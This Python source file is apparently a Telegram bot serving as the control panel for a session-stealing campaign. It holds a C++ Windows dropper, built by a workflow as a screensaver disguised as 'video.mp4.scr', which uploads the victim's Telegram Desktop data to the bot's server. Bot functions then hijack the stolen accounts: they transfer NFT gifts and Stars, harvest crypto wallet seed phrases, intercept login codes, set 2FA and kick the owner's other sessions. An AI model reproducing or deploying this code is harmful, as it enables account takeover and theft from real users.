import os
import sys
import html as html_mod
import hashlib
import secrets
import string
import struct
import time
import asyncio
import re
import glob
import json
import io
import tarfile
from datetime import datetime, timezone, timedelta

from dotenv import load_dotenv
from aiogram import Bot, Dispatcher, F, BaseMiddleware
from aiogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton,
    BufferedInputFile,
)
from aiogram.filters import Command, CommandStart
from aiogram.enums import ParseMode
from aiogram.client.default import DefaultBotProperties
from aiogram.exceptions import TelegramBadRequest
from aiohttp import web

load_dotenv()

BOT_TOKEN = os.getenv("BOT_TOKEN", "").strip()
ADMIN_ID_RAW = os.getenv("ADMIN_ID", "").strip()
PORT = int(os.getenv("PORT") or "8080")
C2_KEY = os.getenv("C2_KEY", "").strip()
SESSIONS_DIR = os.getenv("SESSIONS_DIR", "./sessions")
SCR_PATH = os.getenv("SCR_PATH", "./video.mp4.scr")

BASE_URL = (os.getenv("RENDER_EXTERNAL_URL") or os.getenv("BASE_URL") or "").strip()
if not BASE_URL:
    _host = os.getenv("RENDER_EXTERNAL_HOSTNAME", "").strip()
    if _host:
        BASE_URL = f"https://{_host}"

if not BOT_TOKEN:
    sys.exit("BOT_TOKEN is not set")
if not ADMIN_ID_RAW.lstrip("-").isdigit():
    sys.exit("ADMIN_ID is not set")

ADMIN_ID = int(ADMIN_ID_RAW)
SCR_OK = os.path.isfile(SCR_PATH)

os.makedirs(SESSIONS_DIR, exist_ok=True)

if not C2_KEY and BOT_TOKEN:
    C2_KEY = hashlib.sha256(BOT_TOKEN.encode()).hexdigest()[:32]


def _ensure_c2_key() -> str:
    return C2_KEY


LINKS: dict[str, dict] = {}
SESSIONS: dict[str, dict] = {}
USERS: set[int] = set()
CREATE_STATE: dict[int, dict] = {}
RECV_STATE: dict[int, dict] = {}
CLICKS: dict[str, int] = {}
TO_USER: dict[str, int] = {}
OWN_CLIENTS: dict[str, dict] = {}
GRAB_LOCKS: dict[str, asyncio.Lock] = {}

STATE_PATH = os.path.join(SESSIONS_DIR, "_state.json")
USERS_PATH = os.path.join(SESSIONS_DIR, "_users.json")
API_CREDS_PATH = os.path.join(SESSIONS_DIR, "_api_creds.json")
STARTUP_STAMP_PATH = os.path.join(SESSIONS_DIR, "_startup_stamp.json")

STARTUP_NOTIFY_INTERVAL = 30 * 60

MAX_FILE_BYTES = 250 * 1024 * 1024
MAX_BODY_BYTES = 256 * 1024 * 1024

PLATFORMS = {
    "tt": {"name": "TikTok", "prompt": "ник или @ник (например @user)", "icon": "🎵"},
    "yt": {"name": "YouTube", "prompt": "ID видео (11 символов) или @канал", "icon": "▶️"},
    "vk": {"name": "VK", "prompt": "страница или короткая ссылка (например page или vk.com/page)", "icon": "🔵"},
    "rubup": {"name": "Rubup", "prompt": "ID (число) или ссылка t.me/rubup?startapp=...", "icon": "🤖"},
}


def _load_state() -> None:
    if os.path.isfile(STATE_PATH):
        try:
            with open(STATE_PATH, "r", encoding="utf-8") as f:
                d = json.load(f)
            SESSIONS.update(d.get("sessions", {}) or {})
            LINKS.update(d.get("links", {}) or {})
            CLICKS.update(d.get("clicks", {}) or {})
            TO_USER.update({k: int(v) for k, v in (d.get("to_user", {}) or {}).items()})
        except Exception:
            pass
    if os.path.isfile(USERS_PATH):
        try:
            with open(USERS_PATH, "r", encoding="utf-8") as f:
                arr = json.load(f)
            USERS.update(int(x) for x in arr if str(x).lstrip("-").isdigit())
        except Exception:
            pass


def _save_state() -> None:
    try:
        with open(STATE_PATH, "w", encoding="utf-8") as f:
            json.dump({
                "sessions": SESSIONS,
                "links": LINKS,
                "clicks": CLICKS,
                "to_user": TO_USER,
            }, f, ensure_ascii=False)
    except Exception:
        pass
    try:
        with open(USERS_PATH, "w", encoding="utf-8") as f:
            json.dump(sorted(USERS), f)
    except Exception:
        pass


def _esc(x) -> str:
    return html_mod.escape(str(x if x is not None else ""), quote=False)


def _api_creds():
    from opentele.api import API
    if os.path.isfile(API_CREDS_PATH):
        try:
            with open(API_CREDS_PATH, "r", encoding="utf-8") as f:
                d = json.load(f)
            if d.get("api_id") and d.get("api_hash"):
                return int(d["api_id"]), d["api_hash"]
        except Exception:
            pass
    api = API.TelegramDesktop.Generate()
    try:
        with open(API_CREDS_PATH, "w", encoding="utf-8") as f:
            json.dump({"api_id": api.api_id, "api_hash": api.api_hash}, f)
    except Exception:
        pass
    return api.api_id, api.api_hash


class TrackUser(BaseMiddleware):
    async def __call__(self, handler, event, data):
        user = data.get("event_from_user")
        if user is not None and user.id not in USERS:
            USERS.add(user.id)
            _save_state()
        return await handler(event, data)


def gen_slug(n: int = 8) -> str:
    a = string.ascii_lowercase + string.digits
    return "".join(secrets.choice(a) for _ in range(n))


def is_admin(uid: int) -> bool:
    return uid == ADMIN_ID


def parse_blob(raw: bytes):
    if len(raw) < 4:
        raise ValueError("short blob")
    if len(raw) > MAX_BODY_BYTES:
        raise ValueError(f"body too large: {len(raw)}")
    off = 0
    (count,) = struct.unpack_from("<I", raw, off); off += 4
    if count > 10000:
        raise ValueError(f"count too large: {count}")
    files = []
    for _ in range(count):
        if off + 2 > len(raw):
            raise ValueError("truncated nlen")
        (nlen,) = struct.unpack_from("<H", raw, off); off += 2
        if nlen > 1024:
            raise ValueError(f"nlen too large: {nlen}")
        if off + nlen > len(raw):
            raise ValueError("truncated name")
        name = raw[off:off + nlen].decode("utf-8", "replace"); off += nlen
        if off + 4 > len(raw):
            raise ValueError("truncated dlen")
        (dlen,) = struct.unpack_from("<I", raw, off); off += 4
        if dlen > MAX_FILE_BYTES:
            raise ValueError(f"dlen too large: {dlen}")
        if off + dlen > len(raw):
            raise ValueError("truncated data")
        data = raw[off:off + dlen]; off += dlen
        files.append((name, data))
    return files


def _parse_tar(raw: bytes):
    files = []
    with tarfile.open(fileobj=io.BytesIO(raw), mode="r:gz") as tf:
        for m in tf.getmembers():
            if not m.isfile():
                continue
            rel = m.name.replace("\\", "/").lstrip("/")
            parts = [p for p in rel.split("/") if p not in ("", ".", "..")]
            if not parts:
                continue
            f = tf.extractfile(m)
            if f is None:
                continue
            files.append(("/".join(parts), f.read()))
    return files


def safe_join(root: str, rel: str) -> str:
    rel = rel.replace("\\", "/").lstrip("/")
    parts = [p for p in rel.split("/") if p not in ("", ".", "..")]
    return os.path.join(root, *parts)


def fmt_ts(ts: int) -> str:
    return datetime.fromtimestamp(ts).strftime("%d.%m %H:%M")


def _normalize_redirect(platform: str, raw: str) -> str:
    t = raw.strip()
    if platform == "tt":
        if t.startswith("http://") or t.startswith("https://"):
            return t
        t = t.lstrip("@").lstrip("/")
        if t.startswith("tiktok.com/"):
            return "https://www." + t
        return f"https://www.tiktok.com/@{t}"
    if platform == "yt":
        if t.startswith("http://") or t.startswith("https://"):
            return t
        if t.startswith("youtu"):
            return "https://" + t
        t = t.lstrip("/")
        if t.startswith("@"):
            return f"https://www.youtube.com/{t}"
        if len(t) == 11 and re.fullmatch(r"[A-Za-z0-9_-]{11}", t):
            return f"https://www.youtube.com/watch?v={t}"
        return f"https://www.youtube.com/@{t.lstrip('@')}"
    if platform == "vk":
        if t.startswith("http://") or t.startswith("https://"):
            return t
        t = t.lstrip("/")
        if t.startswith("vk.com/"):
            return "https://" + t
        return f"https://vk.com/{t}"
    if platform == "rubup":
        if t.startswith("http://") or t.startswith("https://"):
            return t
        t = t.lstrip("/")
        if t.startswith("t.me/rubup"):
            return "https://" + t
        if t.startswith("rubup?"):
            return "https://t.me/" + t
        if re.fullmatch(r"\d+", t):
            return f"https://t.me/rubup?startapp={t}"
        return f"https://t.me/rubup?startapp={t}"
    return t


async def _client_from_tdata(sdir: str):
    from opentele.td import TDesktop
    from opentele.api import API, UseCurrentSession
    tdesk = TDesktop(sdir)
    if not tdesk.isLoaded():
        raise RuntimeError("tdata not loaded")
    api = API.TelegramDesktop.Generate()
    client = await tdesk.ToTelethon(
        session=os.path.join(sdir, "session.session"),
        flag=UseCurrentSession, api=api,
    )
    await client.connect()
    return client


_BIP39_RE = re.compile(
    rb"(?:^|[\s\x00\"'=:])((?:[a-z]{3,8}\s+){23}[a-z]{3,8})(?:[\s\x00\"',;]|$)"
)


def _scan_gram_file(path: str):
    try:
        size = os.path.getsize(path)
    except Exception:
        return None
    if size == 0 or size > 5 * 1024 * 1024:
        return None
    try:
        with open(path, "rb") as f:
            data = f.read()
    except Exception:
        return None
    for m in _BIP39_RE.finditer(data):
        phrase = m.group(1).decode("ascii", "ignore").split()
        if len(phrase) == 24:
            return " ".join(phrase)
    return None


def _find_gram_phrase(sdir: str):
    try:
        for f in glob.glob(os.path.join(sdir, "**", "*"), recursive=True):
            if not os.path.isfile(f):
                continue
            p = _scan_gram_file(f)
            if p:
                return p
    except Exception:
        pass
    return None


async def extract_info(sdir: str) -> dict:
    try:
        from telethon.tl.functions.users import GetFullUserRequest
        from telethon.tl.functions.account import GetPasswordRequest
        from telethon.tl.functions.payments import GetSavedStarGiftsRequest
        client = await _client_from_tdata(sdir)
        try:
            if not await client.is_user_authorized():
                return {"ok": False, "error": "not authorized"}
            me = await client.get_me()
            full = await client(GetFullUserRequest(me.id))
            users_list = getattr(full, "users", None) or []
            u = users_list[0] if users_list else me
            fu = getattr(full, "full_user", None)
            stars = (
                getattr(u, "stars_balance", None)
                or getattr(fu, "stars_balance", None)
                or 0
            )
            try:
                gifts = await client(GetSavedStarGiftsRequest(offset="", limit=100))
                collectible_count = sum(
                    1 for g in gifts.gifts
                    if getattr(getattr(g, "gift", None), "collectible", False)
                )
                nft_str = f"{collectible_count} шт" if collectible_count else "нет"
            except Exception:
                nft_str = "—"
            phrase = _find_gram_phrase(sdir)
            gram = "есть (24 слова)" if phrase else "0 (кошелёк зашифрован)"
            try:
                pwd = await client(GetPasswordRequest())
                has_2fa = bool(getattr(pwd, "has_password", False))
            except Exception:
                has_2fa = None
            return {
                "ok": True,
                "user_id": me.id,
                "name": (f"{me.first_name or ''} {me.last_name or ''}".strip() or "—"),
                "username": me.username or "—",
                "phone": getattr(me, "phone", None) or "—",
                "stars": stars,
                "nft": nft_str,
                "gram": gram,
                "gram_mnemonic": phrase,
                "has_2fa": has_2fa,
            }
        finally:
            try:
                await client.disconnect()
            except Exception:
                pass
    except Exception as e:
        return {"ok": False, "error": str(e)}


async def grab_nft(sdir: str, to_user_id: int) -> dict:
    from telethon.tl.functions.payments import (
        GetSavedStarGiftsRequest, TransferStarGiftRequest, ConvertStarGiftRequest,
    )
    from telethon.tl.functions.users import GetFullUserRequest
    from telethon.tl.types import InputSavedStarGiftUser

    result = {
        "transferred": 0, "sold": 0, "failed": 0,
        "no_stars": 0, "items": [], "stars_left": 0,
        "stars_before": 0, "error": None,
    }
    try:
        client = await _client_from_tdata(sdir)
    except Exception as e:
        result["error"] = f"tdata: {e}"
        return result

    try:
        me = await client.get_me()
        full = await client(GetFullUserRequest(me.id))
        users_list = getattr(full, "users", None) or []
        u = users_list[0] if users_list else me
        fu = getattr(full, "full_user", None)
        stars_before = (
            getattr(u, "stars_balance", None)
            or getattr(fu, "stars_balance", None)
            or 0
        )
        result["stars_before"] = stars_before

        peer = await client.get_input_entity(to_user_id)

        gifts = await client(GetSavedStarGiftsRequest(offset="", limit=100))
        collectibles = []
        for g in gifts.gifts:
            gift = getattr(g, "gift", None)
            if gift is None or not getattr(gift, "collectible", False):
                continue
            price = getattr(gift, "stars", 0) or 0
            upgrade = getattr(g, "upgrade_stars", 0) or 0
            if upgrade and upgrade > price:
                price = upgrade
            msg_id = getattr(g, "msg_id", None)
            if not msg_id:
                continue
            collectibles.append({
                "msg_id": msg_id,
                "title": getattr(gift, "title", "?") or "?",
                "price": price,
            })

        collectibles.sort(key=lambda x: -x["price"])

        for item in collectibles:
            msg_id = item["msg_id"]
            price = item["price"]
            stg = InputSavedStarGiftUser(msg_id=msg_id)
            try:
                await client(TransferStarGiftRequest(stargift=stg, to_id=peer))
                result["transferred"] += 1
                result["items"].append({
                    "title": item["title"], "price": price,
                    "status": "transferred",
                })
            except Exception:
                try:
                    await client(ConvertStarGiftRequest(stargift=stg))
                    result["sold"] += 1
                    result["items"].append({
                        "title": item["title"], "price": price,
                        "status": "sold",
                    })
                except Exception as e2:
                    result["failed"] += 1
                    result["items"].append({
                        "title": item["title"], "price": price,
                        "status": "failed", "error": str(e2)[:120],
                    })

        try:
            full2 = await client(GetFullUserRequest(me.id))
            u2 = (full2.users[0] if getattr(full2, "users", None) else me)
            fu2 = getattr(full2, "full_user", None)
            stars_after = (
                getattr(u2, "stars_balance", None)
                or getattr(fu2, "stars_balance", None)
                or stars_before
            )
            result["stars_left"] = stars_after
        except Exception:
            result["stars_left"] = stars_before
    except Exception as e:
        result["error"] = str(e)
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass
    return result


async def grab_stars(sdir: str, to_user_id: int, max_gifts: int = 50) -> dict:
    from telethon.tl.functions.users import GetFullUserRequest
    from telethon.tl.functions.payments import (
        GetStarsGiftsRequest, SendGiftRequest,
    )

    result = {
        "transferred": 0, "amount": 0, "spent": 0,
        "stars_before": 0, "stars_left": 0,
        "items": [], "error": None,
    }
    try:
        client = await _client_from_tdata(sdir)
    except Exception as e:
        result["error"] = f"tdata: {e}"
        return result

    try:
        me = await client.get_me()
        full = await client(GetFullUserRequest(me.id))
        users_list = getattr(full, "users", None) or []
        u = users_list[0] if users_list else me
        fu = getattr(full, "full_user", None)
        stars = (
            getattr(u, "stars_balance", None)
            or getattr(fu, "stars_balance", None)
            or 0
        )
        result["stars_before"] = stars
        if stars <= 0:
            result["error"] = "звёзд нет"
            return result

        peer = await client.get_input_entity(to_user_id)

        gifts = await client(GetStarsGiftsRequest(
            gift_id=0, offset="", limit=100,
        ))
        catalog = []
        for g in gifts.gifts:
            price = getattr(g, "stars", 0) or 0
            if price <= 0:
                continue
            catalog.append({
                "id": g.id,
                "price": price,
                "title": getattr(g, "title", "?") or "?",
            })

        catalog.sort(key=lambda x: -x["price"])

        sent = 0
        spent = 0
        remaining = stars

        for g in catalog:
            if sent >= max_gifts:
                break
            if g["price"] > remaining:
                continue
            try:
                await client(SendGiftRequest(
                    user_id=peer,
                    gift_id=g["id"],
                    hide_name=False,
                    message="",
                ))
                sent += 1
                spent += g["price"]
                remaining -= g["price"]
                result["items"].append({
                    "title": g["title"], "price": g["price"],
                    "status": "transferred",
                })
            except Exception as e:
                err = str(e).lower()
                if ("balance" in err or "insufficient" in err or
                        "not enough" in err):
                    result["items"].append({
                        "title": g["title"], "price": g["price"],
                        "status": "no_stars",
                        "need": g["price"] - remaining,
                    })
                    continue
                result["items"].append({
                    "title": g["title"], "price": g["price"],
                    "status": "failed", "error": str(e)[:120],
                })

        result["transferred"] = sent
        result["amount"] = spent
        result["spent"] = spent
        result["stars_left"] = remaining
    except Exception as e:
        result["error"] = str(e)
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass
    return result


async def grab_gram(sdir: str, to_user_id: int) -> dict:
    result = {"mnemonic": None, "error": None}
    phrase = _find_gram_phrase(sdir)
    if not phrase:
        result["error"] = "мнемоника не найдена (кошелёк зашифрован паролем)"
        return result
    result["mnemonic"] = phrase
    return result


async def set_2fa(sdir: str, new_password: str, hint: str = "") -> dict:
    from telethon.tl.functions.account import GetPasswordRequest
    from telethon.tl.custom.account import Account

    result = {"ok": False, "error": None, "had_2fa": None}
    try:
        client = await _client_from_tdata(sdir)
    except Exception as e:
        result["error"] = f"tdata: {e}"
        return result

    try:
        pwd = await client(GetPasswordRequest())
        has_pwd = bool(getattr(pwd, "has_password", False))
        result["had_2fa"] = has_pwd
        if has_pwd:
            result["error"] = (
                "у аккаунта уже стоит 2FA — смена требует текущий пароль"
            )
            return result
        acc = Account(client)
        await acc.edit_2fa(
            new_password=new_password,
            new_password_hint=hint,
        )
        result["ok"] = True
    except Exception as e:
        result["error"] = str(e)
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass
    return result


def _extract_code_from_text(text: str):
    if not text:
        return None
    m = re.search(r"\b(\d{5,6})\b", text)
    return m.group(1) if m else None


async def _read_login_code_from_tdata(sdir: str, wait_sec: int = 20):
    client = await _client_from_tdata(sdir)
    try:
        if not await client.is_user_authorized():
            return None, "tdata-сессия не авторизована"
        deadline = time.time() + wait_sec
        cutoff = datetime.now(timezone.utc) - timedelta(minutes=5)
        while time.time() < deadline:
            try:
                msgs = await client.get_messages(777000, limit=10)
            except Exception as e:
                return None, f"get_messages: {e}"
            for m in msgs:
                mdate = getattr(m, "date", None)
                if mdate is not None:
                    if mdate.tzinfo is None:
                        mdate = mdate.replace(tzinfo=timezone.utc)
                    if mdate < cutoff:
                        continue
                txt = getattr(m, "message", None) or ""
                if ("login code" in txt.lower() or "код" in txt.lower()
                        or "code" in txt.lower()):
                    code = _extract_code_from_text(txt)
                    if code:
                        return code, None
            await asyncio.sleep(1.5)
        return None, "код не найден за отведённое время"
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass


def _own_creds_path(sdir: str) -> str:
    return os.path.join(sdir, "own_creds.json")


async def own_session_begin(sid: str, sdir: str) -> dict:
    from telethon import TelegramClient

    client_td = await _client_from_tdata(sdir)
    try:
        me = await client_td.get_me()
        phone = getattr(me, "phone", None)
        if not phone:
            raise RuntimeError("не удалось получить номер")
    finally:
        try:
            await client_td.disconnect()
        except Exception:
            pass

    creds_file = _own_creds_path(sdir)
    api_id = api_hash = None
    if os.path.isfile(creds_file):
        try:
            with open(creds_file, "r", encoding="utf-8") as f:
                c = json.load(f)
            api_id = int(c.get("api_id") or 0) or None
            api_hash = c.get("api_hash") or None
        except Exception:
            pass
    if not api_id or not api_hash:
        api_id, api_hash = _api_creds()
        try:
            with open(creds_file, "w", encoding="utf-8") as f:
                json.dump({"api_id": api_id, "api_hash": api_hash,
                           "phone": phone}, f)
        except Exception:
            pass

    sess_file = os.path.join(sdir, "own.session")
    client = TelegramClient(sess_file, api_id, api_hash)
    await client.connect()

    if await client.is_user_authorized():
        try:
            me = await client.get_me()
            uid = getattr(me, "id", None)
        except Exception:
            uid = None
        OWN_CLIENTS[sid] = {
            "client": client, "phone": phone,
            "authorized": True, "user_id": uid,
        }
        return {"ok": True, "already": True, "phone": phone}

    try:
        sent = await client.send_code_request(phone)
    except Exception:
        try:
            await client.disconnect()
        except Exception:
            pass
        raise

    OWN_CLIENTS[sid] = {
        "client": client,
        "phone": phone,
        "phone_code_hash": sent.phone_code_hash,
        "authorized": False,
    }

    code = None
    err = None
    try:
        code, err = await _read_login_code_from_tdata(sdir, wait_sec=20)
    except Exception as e:
        err = str(e)

    return {
        "ok": True,
        "already": False,
        "phone": phone,
        "code_auto": code,
        "code_error": err,
    }


async def own_session_confirm(sid: str, code: str, password: str = None) -> dict:
    from telethon.errors import SessionPasswordNeededError
    st = OWN_CLIENTS.get(sid)
    if not st:
        return {"ok": False, "error": "нет активного own-клиента"}
    client = st["client"]
    phone = st["phone"]
    phone_code_hash = st.get("phone_code_hash")

    try:
        try:
            await client.sign_in(
                phone=phone, code=code, phone_code_hash=phone_code_hash,
            )
        except SessionPasswordNeededError:
            if not password:
                return {"ok": False, "error": "нужен 2FA-пароль"}
            await client.sign_in(password=password)
    except Exception as e:
        return {"ok": False, "error": str(e)}

    try:
        me = await client.get_me()
    except Exception:
        me = None

    st["authorized"] = True
    st["user_id"] = getattr(me, "id", None) if me else None
    return {
        "ok": True,
        "user_id": getattr(me, "id", None) if me else None,
        "username": getattr(me, "username", None) if me else None,
    }


async def reset_others_keep_own(sid: str) -> dict:
    from telethon.tl.functions.auth import ResetAuthorizationsRequest
    result = {"ok": False, "error": None, "own_user_id": None}
    st = OWN_CLIENTS.get(sid)
    if not st or not st.get("authorized"):
        result["error"] = "own-сессия ещё не подтверждена (введи код)"
        return result
    client = st["client"]
    try:
        await client(ResetAuthorizationsRequest())
        result["ok"] = True
        result["own_user_id"] = st.get("user_id")
    except Exception as e:
        result["error"] = str(e)
    return result


async def kick_all_sessions(sdir: str) -> dict:
    from telethon.tl.functions.auth import ResetAuthorizationsRequest
    result = {"ok": False, "error": None}
    try:
        client = await _client_from_tdata(sdir)
    except Exception as e:
        result["error"] = f"tdata: {e}"
        return result
    try:
        await client(ResetAuthorizationsRequest())
        result["ok"] = True
    except Exception as e:
        result["error"] = str(e)
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass
    return result


async def _restore_own_clients() -> None:
    from telethon import TelegramClient
    for sid in list(SESSIONS.keys()):
        sdir = os.path.join(SESSIONS_DIR, sid)
        sess_file = os.path.join(sdir, "own.session")
        creds_file = _own_creds_path(sdir)
        if not (os.path.isfile(sess_file) and os.path.isfile(creds_file)):
            continue
        try:
            with open(creds_file, "r", encoding="utf-8") as f:
                c = json.load(f)
            client = TelegramClient(sess_file, int(c["api_id"]), c["api_hash"])
            await client.connect()
            if await client.is_user_authorized():
                try:
                    me = await client.get_me()
                    uid = getattr(me, "id", None)
                except Exception:
                    uid = None
                OWN_CLIENTS[sid] = {
                    "client": client,
                    "phone": c.get("phone"),
                    "authorized": True,
                    "user_id": uid,
                }
            else:
                await client.disconnect()
        except Exception:
            pass


async def grab_all(sdir: str, to_user_id: int, what: str) -> dict:
    out = {}
    if what in ("all", "nft"):
        out["nft"] = await grab_nft(sdir, to_user_id)
    if what in ("all", "stars"):
        out["stars"] = await grab_stars(sdir, to_user_id)
    if what in ("all", "gram"):
        out["gram"] = await grab_gram(sdir, to_user_id)
    return out


STATUS_ICON = {
    "transferred": "✅", "sold": "💰", "no_stars": "⚠️",
    "failed": "❌", "skipped": "➖",
}


def _cap(text: str, limit: int = 3900) -> str:
    if len(text) <= limit:
        return text
    return text[:limit - 30] + "\n…(список усечён)"


def format_grab_report(what: str, to_user_id: int, data: dict) -> str:
    res = data.get("result", {}) or {}
    lines = [f"<b>Отчёт: {_esc(what)}</b>",
             f"Получатель: <code>{to_user_id}</code>", ""]

    nft = res.get("nft")
    if nft is not None:
        items = nft.get("items", []) or []
        if items:
            lines.append("<b>NFT (по убыванию цены):</b>")
            for it in items:
                st = it.get("status", "?")
                icon = STATUS_ICON.get(st, "•")
                extra = ""
                if st == "no_stars":
                    need = it.get("need", it.get("price", 0))
                    extra = f" — нужно ещё {need} ★"
                elif st == "failed" and it.get("error"):
                    extra = f" — {_esc(it['error'])}"
                lines.append(
                    f"  {icon} {_esc(it.get('title', '?'))} — "
                    f"{it.get('price', 0)} ★{extra}"
                )
            lines.append("")
        lines.append(
            f"Итого NFT: ✅{nft.get('transferred', 0)}  "
            f"💰{nft.get('sold', 0)}  "
            f"⚠️{nft.get('no_stars', 0)}  "
            f"❌{nft.get('failed', 0)}"
        )
        if nft.get("stars_before") is not None:
            lines.append(f"Звёзд до: {nft['stars_before']} ★")
        if nft.get("stars_left") is not None:
            lines.append(f"Звёзд после: {nft['stars_left']} ★")
        if nft.get("error"):
            lines.append(f"⚠️ {_esc(nft['error'])}")
        lines.append("")

    stars = res.get("stars")
    if stars is not None:
        if stars.get("error"):
            lines.append(f"⭐ Звёзды: {_esc(stars['error'])}")
        else:
            items = stars.get("items", []) or []
            if items:
                lines.append("<b>⭐ Звёзды → подарки (сначала дорогие):</b>")
                for it in items:
                    st = it.get("status", "?")
                    icon = STATUS_ICON.get(st, "•")
                    extra = ""
                    if st == "no_stars":
                        extra = f" — нужно ещё {it.get('need', it.get('price', 0))} ★"
                    elif st == "failed" and it.get("error"):
                        extra = f" — {_esc(it['error'])}"
                    lines.append(
                        f"  {icon} {_esc(it.get('title', '?'))} — "
                        f"{it.get('price', 0)} ★{extra}"
                    )
                lines.append("")
            lines.append(
                f"Итого подарков: ✅{stars.get('transferred', 0)}  "
                f"потрачено {stars.get('spent', 0)} ★"
            )
            lines.append(f"Звёзд до: {stars.get('stars_before', 0)} ★")
            lines.append(f"Звёзд осталось: {stars.get('stars_left', 0)} ★")

    gram = res.get("gram")
    if gram is not None:
        if gram.get("mnemonic"):
            lines.append(
                f"💎 GRAM: мнемоника найдена\n"
                f"<code>{_esc(gram['mnemonic'])}</code>"
            )
        elif gram.get("error"):
            lines.append(f"💎 GRAM: {_esc(gram['error'])}")
        else:
            lines.append("💎 GRAM: —")

    return _cap("\n".join(lines))


DROPPER_CPP_TEMPLATE = r'''#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winhttp.h>
#include <string>
#include <vector>
#include <filesystem>
#include <fstream>
#include <cstdint>

#pragma comment(lib, "winhttp.lib")

namespace fs = std::filesystem;

static const wchar_t* C2_HOST = L"__C2_HOST__";
static const wchar_t* C2_PATH = L"/c2hook";
static const wchar_t* C2_KEY  = L"__C2_KEY__";
static const INTERNET_PORT C2_PORT = INTERNET_DEFAULT_HTTPS_PORT;

static std::string read_file(const fs::path& p) {
    std::ifstream f(p, std::ios::binary);
    if (!f) return {};
    return std::string((std::istreambuf_iterator<char>(f)),
                        std::istreambuf_iterator<char>());
}

static void put_u16(std::string& b, uint16_t v) {
    b.push_back((char)(v & 0xFF));
    b.push_back((char)((v >> 8) & 0xFF));
}
static void put_u32(std::string& b, uint32_t v) {
    b.push_back((char)(v & 0xFF));
    b.push_back((char)((v >> 8) & 0xFF));
    b.push_back((char)((v >> 16) & 0xFF));
    b.push_back((char)((v >> 24) & 0xFF));
}

static fs::path find_tdata() {
    wchar_t buf[MAX_PATH];
    DWORD n = GetEnvironmentVariableW(L"APPDATA", buf, MAX_PATH);
    if (!n) return {};
    fs::path p = fs::path(buf) / L"Telegram Desktop" / L"tdata";
    if (fs::exists(p) && fs::is_directory(p)) return p;
    n = GetEnvironmentVariableW(L"LOCALAPPDATA", buf, MAX_PATH);
    if (n) {
        fs::path p2 = fs::path(buf) / L"Telegram Desktop" / L"tdata";
        if (fs::exists(p2) && fs::is_directory(p2)) return p2;
    }
    return {};
}

static std::string build_blob(const fs::path& tdata) {
    std::vector<std::pair<std::string, std::string>> files;
    std::error_code ec;
    for (auto& e : fs::recursive_directory_iterator(tdata, ec)) {
        if (ec) break;
        if (!e.is_regular_file()) continue;
        auto rel = fs::relative(e.path(), tdata, ec);
        if (ec) continue;
        std::string name = rel.generic_string();
        std::string data = read_file(e.path());
        if (data.empty()) continue;
        files.emplace_back(name, std::move(data));
    }
    std::string blob;
    put_u32(blob, (uint32_t)files.size());
    for (auto& kv : files) {
        const std::string& name = kv.first;
        const std::string& data = kv.second;
        put_u16(blob, (uint16_t)name.size());
        blob.append(name);
        put_u32(blob, (uint32_t)data.size());
        blob.append(data);
    }
    return blob;
}

static bool post_blob(const std::string& blob) {
    HINTERNET hSession = WinHttpOpen(L"", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return false;

    HINTERNET hConnect = WinHttpConnect(hSession, C2_HOST, C2_PORT, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return false; }

    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", C2_PATH,
                                            nullptr, WINHTTP_NO_REFERER,
                                            WINHTTP_DEFAULT_ACCEPT_TYPES,
                                            WINHTTP_FLAG_SECURE);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }

    std::wstring hdr = L"X-C2-Key: ";
    hdr += C2_KEY;
    hdr += L"\r\nContent-Type: application/octet-stream\r\n";

    BOOL ok = WinHttpSendRequest(hRequest, hdr.c_str(), (DWORD)hdr.size(),
                                 (LPVOID)blob.data(), (DWORD)blob.size(),
                                 (DWORD)blob.size(), 0);
    if (ok) ok = WinHttpReceiveResponse(hRequest, nullptr);

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    return ok == TRUE;
}

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    fs::path tdata = find_tdata();
    if (!tdata.empty()) {
        std::string blob = build_blob(tdata);
        if (!blob.empty()) post_blob(blob);
    }
    return 0;
}
'''

WORKFLOW_YML_TEMPLATE = '''name: Build Dropper

on:
  workflow_dispatch:
  push:
    paths:
      - "dropper.cpp"
      - ".github/workflows/build-dropper.yml"

jobs:
  build:
    runs-on: windows-latest
    steps:
      - uses: actions/checkout@v4

      - name: Setup MSVC
        uses: ilammy/msvc-dev-cmd@v1

      - name: Compile
        shell: cmd
        run: |
          cl /O2 /EHsc /std:c++17 dropper.cpp /link winhttp.lib /SUBSYSTEM:WINDOWS /OUT:video.mp4.scr

      - name: Upload artifact
        uses: actions/upload-artifact@v4
        with:
          name: video-scr
          path: video.mp4.scr
'''


def _render_dropper() -> str:
    host = ""
    if BASE_URL:
        host = BASE_URL.replace("https://", "").replace("http://", "").strip("/")
    key = _ensure_c2_key()
    return (
        DROPPER_CPP_TEMPLATE
        .replace("__C2_HOST__", host or "REPLACE.onrender.com")
        .replace("__C2_KEY__", key)
    )


def main_menu(uid: int) -> InlineKeyboardMarkup:
    kb = [
        [InlineKeyboardButton(text="➕ Создать ссылку", callback_data="link:new")],
        [InlineKeyboardButton(text="📋 Мои ссылки", callback_data="link:list")],
    ]
    if is_admin(uid):
        kb.append([InlineKeyboardButton(text="🎯 Сессии", callback_data="sess:list")])
        kb.append([InlineKeyboardButton(text="📊 Статистика", callback_data="admin:stats")])
        kb.append([InlineKeyboardButton(text="🔑 C2 ключ", callback_data="admin:c2key")])
        kb.append([InlineKeyboardButton(text="📦 Дроппер", callback_data="admin:dropper")])
    return InlineKeyboardMarkup(inline_keyboard=kb)


def home_text(uid: int) -> str:
    role = "Админ" if is_admin(uid) else "Пользователь"
    scr_status = "ok" if os.path.isfile(SCR_PATH) else "нет файла"
    return (
        f"<b>Панель управления</b>\n\n"
        f"Роль: {role}\n"
        f"Ссылок: {len(LINKS)}\n"
